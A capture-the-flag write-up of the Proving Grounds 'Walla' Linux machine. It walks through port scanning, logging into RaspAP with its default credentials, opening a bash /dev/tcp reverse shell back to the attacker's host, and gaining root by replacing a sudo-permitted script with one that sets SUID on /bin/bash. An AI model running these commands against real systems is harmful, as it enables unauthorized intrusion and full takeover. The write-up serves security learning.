---
title: Walla
parent: Boxes
---

# Walla
{: .no_toc }

**Platform:** Proving Grounds · **OS:** Linux · **Difficulty:** Intermediate

Root came down to three things: a service hiding on a non-standard port, a web app shipping with documented default credentials, and a root-run script sitting in a writable location.

<details open markdown="block">
<summary>Contents</summary>
{: .text-delta }
1. TOC
{:toc}
</details>

---

{: .warning }
> This is a machine I was authorised to attack on the Proving Grounds lab network. Nothing here should be run against a host you don't own or have explicit permission to test.

## Recon

The first scan came back almost empty — nothing useful on the common ports. The lesson: **don't trust a default scan on this box.** A full-range scan is what turned up the real service.

```bash
export TARGET=<walla-ip>
export LHOST=<attacker-ip>    # my tun0 / VPN address

# First pass found nothing I could use, so scan every port
nmap -p- -sT -T4 -v --open $TARGET
# -> 8091/tcp open

# Re-scan the interesting port in depth
nmap -p 8091 -sC -sV $TARGET
```

Port **8091** was serving a **RaspAP** web interface — the admin panel for a Raspberry Pi access-point project.

{: .lesson }
> An "empty" first scan usually means the service is on an odd port. Run `nmap -p-` before concluding a box is firewalled or dead.

## Foothold

### Default credentials

RaspAP ships with a well-known default login, documented in its own project README:

```
admin : secret
```

That worked straight away. Once inside, the admin UI exposed a **console / terminal tab** — the app lets an authenticated admin run commands on the host. That's all the foothold I needed.

### Reverse shell

With a listener up on my machine:

```bash
# on my attacking box
nc -lvnp 42042
```

I ran this in the web console tab:

```bash
bash -c 'bash -i >& /dev/tcp/$LHOST/42042 0>&1'
```

A shell came back as **`www-data`**.

{: .tip }
> A web app with a built-in "console", "terminal" or "diagnostics → run command" feature is a foothold in itself once you're authenticated. Check for default or reused credentials before reaching for an exploit.

## Privilege escalation

First thing on any Linux shell — what can this user run as root?

```bash
sudo -l
```

```text
Matching Defaults entries for www-data on walla:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User www-data may run the following commands on walla:
    (ALL) NOPASSWD: /sbin/ifup
    (ALL) NOPASSWD: /usr/bin/python /home/walter/wifi_reset.py
    (ALL) NOPASSWD: /bin/systemctl start hostapd.service
    (ALL) NOPASSWD: /bin/systemctl stop hostapd.service
    (ALL) NOPASSWD: /bin/systemctl start dnsmasq.service
    (ALL) NOPASSWD: /bin/systemctl stop dnsmasq.service
    (ALL) NOPASSWD: /bin/systemctl restart dnsmasq.service
```

The one that stands out:

```text
(ALL) NOPASSWD: /usr/bin/python /home/walter/wifi_reset.py
```

I can run **`python` against a script in `/home/walter/`** as root, no password. The trick isn't the Python binary — it's that the *script itself* lives in a directory `www-data` can write to. So I don't need to exploit anything in the original script; I just replace it.

### Swap the script

Keep the original around (tidy, and reversible), then drop in my own:

```bash
cd /home/walter
mv wifi_reset.py wifi_reset_old.py

cat > wifi_reset.py <<'EOF'
import os
os.system("chmod +s /bin/bash")
EOF
```

That sets the **SUID bit on `/bin/bash`**. Then trigger it through the allowed `sudo` rule:

```bash
sudo /usr/bin/python /home/walter/wifi_reset.py
```

### Cash it in

With `/bin/bash` now SUID-root, `-p` keeps the elevated privileges instead of dropping them:

```bash
bash -p
id
# uid=33(www-data) gid=33(www-data) euid=0(root) ...
```

**Rooted.**

{: .lesson }
> A `sudo` rule that points at a script in a **writable path** is game over — it doesn't matter what the script originally does. Always check the ownership and permissions of *the file* a privileged command runs, not just the command. `ls -l /home/walter/wifi_reset.py` tells you everything.

## In the wild

This box isn't just a lab puzzle — every step maps to a real class of attack that has caused real damage.

### RaspAP has a history of remote code execution

The foothold here was default creds + a built-in console, but RaspAP itself has shipped genuine, CVE-rated remote code execution bugs:

| CVE | Type | Impact | Affected |
|:----|:-----|:-------|:---------|
| [CVE-2021-33357](https://nvd.nist.gov/vuln/detail/CVE-2021-33357) | **Unauthenticated** command injection (`iface` in `get_netcfg.php`) | **CVSS 10.0** — critical, runs commands with no login | prior to 2.6.6 |
| [CVE-2022-39986](https://nvd.nist.gov/vuln/detail/CVE-2022-39986) | **Unauthenticated** command injection (`cfg_id`, OpenVPN) | Runs commands **as root**, no credentials needed | 2.8.0–2.8.7 |
| [CVE-2026-24788](https://nvd.nist.gov/vuln/detail/CVE-2026-24788) | Authenticated OS command injection | Arbitrary OS commands for any logged-in user | prior to 3.3.6 |

{: .note }
> Researchers at Checkmarx [chained multiple RaspAP flaws](https://checkmarx.com/blog/chained-raspap-vulnerabilities-grant-root-level-access/) to go from no access to **root** on the device. The box's "log in with defaults, then run a command" path is the hand-done version of exactly that.

### Default credentials: how the internet broke in 2016

The login that let me in — `admin:secret` — is the same weakness behind one of the largest attacks in internet history. The **Mirai** botnet spread by trying a list of ~60 factory-default username/password pairs against internet-exposed IoT devices, and compromised **over 600,000** of them.

On **21 October 2016**, Mirai-infected cameras and routers were pointed at the DNS provider **Dyn** in a DDoS peaking around **1.2 Tbps** — at the time the largest ever recorded. The collateral damage took **Twitter, Netflix, Reddit, Spotify, GitHub and PayPal** offline for much of the US east coast and Europe. The owners of the devices never knew their hardware was part of it.

{: .warning }
> Default credentials aren't a lab convenience — they're a live, internet-scale liability. The first thing I do with any known software is check whether it ships with a documented default login.

### Writable root-run scripts: the quiet privesc

The root here came from a `sudo` rule pointing at a script in a writable directory. This rarely gets its own CVE — it's a *deployment mistake*, not a software bug — which is exactly why it's so common and so dangerous. It's one of the first things automated enumeration tools (LinPEAS, `pspy`) flag, and a staple of real post-exploitation: if an attacker can edit a file that root executes, the attacker *is* root. The lesson generalises far beyond this box.

**Sources:** [NVD — RaspAP CVEs](https://nvd.nist.gov/vuln/detail/CVE-2022-39986) · [Checkmarx: chained RaspAP → root](https://checkmarx.com/blog/chained-raspap-vulnerabilities-grant-root-level-access/) · [Cloudflare: inside the Mirai IoT botnet](https://blog.cloudflare.com/inside-mirai-the-infamous-iot-botnet-a-retrospective-analysis) · [Rapid7: Mirai FAQ](https://www.rapid7.com/blog/post/2016/10/25/mirai-faq-when-iot-attacks/)

## Reflection

| What | Takeaway |
|:-----|:---------|
| Recon | The default `nmap` scan lied. `-p-` is not optional. |
| Foothold | Known software → look up its default creds and built-in features first. |
| Privesc | The vulnerability was the **location** of the `sudo` script, not its contents. |

**What I'd do faster next time:** jump straight to a full port scan when the quick scan looks bare, and read the `sudo -l` output for *writable targets* before anything else.

**Cleanup I'd remember on a real engagement:** restore the original script (`mv wifi_reset_old.py wifi_reset.py`) and remove the SUID bit (`chmod -s /bin/bash`) when done.
